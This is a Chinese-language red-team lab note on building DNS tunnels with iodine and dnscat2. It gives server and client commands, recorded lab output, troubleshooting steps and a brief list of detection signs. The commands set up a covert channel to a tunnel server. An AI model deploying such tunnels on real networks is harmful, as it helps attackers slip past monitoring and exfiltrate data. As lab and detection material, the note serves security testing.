# DNS 隧道 iodine / dnscat2（R-TOOL-12）

- 适用系统与版本：Linux；实测 iodine 0.7.0、dnscat 0.07、dnscat2-server（Ruby 3.3.8）（Kali Rolling 2026.3，WSL2）。
- 前提：iodine/dnscat2 服务端需要 root（监听 53 并创建 TUN）；**服务端必须保持 stdin 打开**，脚本中要接长驻管道（`run12.txt`、`run15.txt`）。
- 占位符：`<DOMAIN>`、`<PASSWORD>`、`<DNS_IP>`、`<SECRET>`。
- 证据状态：靶场实测（`work/redteam/lab-20261230/raw/run11.txt`、`run12.txt`、`run15.txt`、`run15b.txt`）。

## iodine

```bash
# 服务端：-f 前台；-c 客户端间互连；-P 口令；<TUN_IP> 隧道地址；<DOMAIN> 隧道域名
(while true; do sleep 5; done) | iodined -f -c -P <PASSWORD> 10.0.0.1 <DOMAIN>
# 客户端：-f 前台；-P 同口令；<DNS_IP> 为服务端 53 端口地址
iodine -f -P <PASSWORD> <DNS_IP> <DOMAIN>
```

实测（`run11.txt` 13–42 行）：服务端 `Opened dns0`、`IP 10.0.0.1`、`MTU 1130`、`Listening`；客户端 `Opened dns1`、`Using DNS type NULL queries`、`Version ok, both using protocol v 0x00000502. You are user #0`、`Setting IP of dns1 to 10.0.0.2`、`Server tunnel IP is 10.0.0.1`；`ping -c 2 10.0.0.1` 2/2、0% loss、rtt 0.043 ms。

## dnscat2

```bash
# 服务端：--dns host=,port= 指定监听；后接隧道域名；启动后打印 secret 与客户端命令
(while true; do sleep 10; done) | dnscat2-server --dns host=127.0.0.1,port=53 <DOMAIN>
# 客户端探测：--secret 必填；--ping 只做握手验证；--dns 里可带 domain=
dnscat --secret=<SECRET> --dns server=<DNS_IP>,port=53,domain=<DOMAIN> --ping
```

实测（`run15.txt`、`run15b.txt`）：服务端 `Starting Dnscat2 DNS server on 127.0.0.1:53 [domains = lab.local]`、`UNCONN 127.0.0.1:53 users:(("ruby",...))`；客户端 `Ping response received! This seems like a valid dnscat2 server.`。无服务端时 `[[ ERROR ]] :: DNS: RCODE_NAME_ERROR`；客户端同时用 `--dns` 和命令行域名会报 `It looks like you used --dns and also passed a domain on the commandline`（`run12.txt` 41–49 行）。

## 失败输出与下一分支

- 服务端启动后立刻退出、日志 `Input thread is over` → stdin 被关闭，改用 `(while true; do sleep N; done) | ...`（`run12.txt` 29–40 行）。
- 客户端 `The server hasn't returned a valid response in the last 20 attempts.. closing session.` → 服务端未监听/域名不匹配/53 被占（`run14.txt` 74–77 行）。
- 端口 53 被系统 named 占用 → 停 named 或换端口（客户端 `--dns server=ip,port=...` 指定）。
- 公网场景需要域名 NS 记录指向隧道服务器，靶场用 `127.0.0.1` 直连即可。

## 对应检测观测

- 大量 TXT/NULL 型 DNS 查询、超长随机子域；DNS 出站流量中异常查询频率是 DNS 隧道的主要特征。

## 来源与许可

- iodine 0.7.0（yveszoundi/iodine），ISC；dnscat2（iagox86），BSD-3-Clause；原始输出 `work/redteam/lab-20261230/raw/run11.txt`、`run12.txt`、`run15*.txt`。
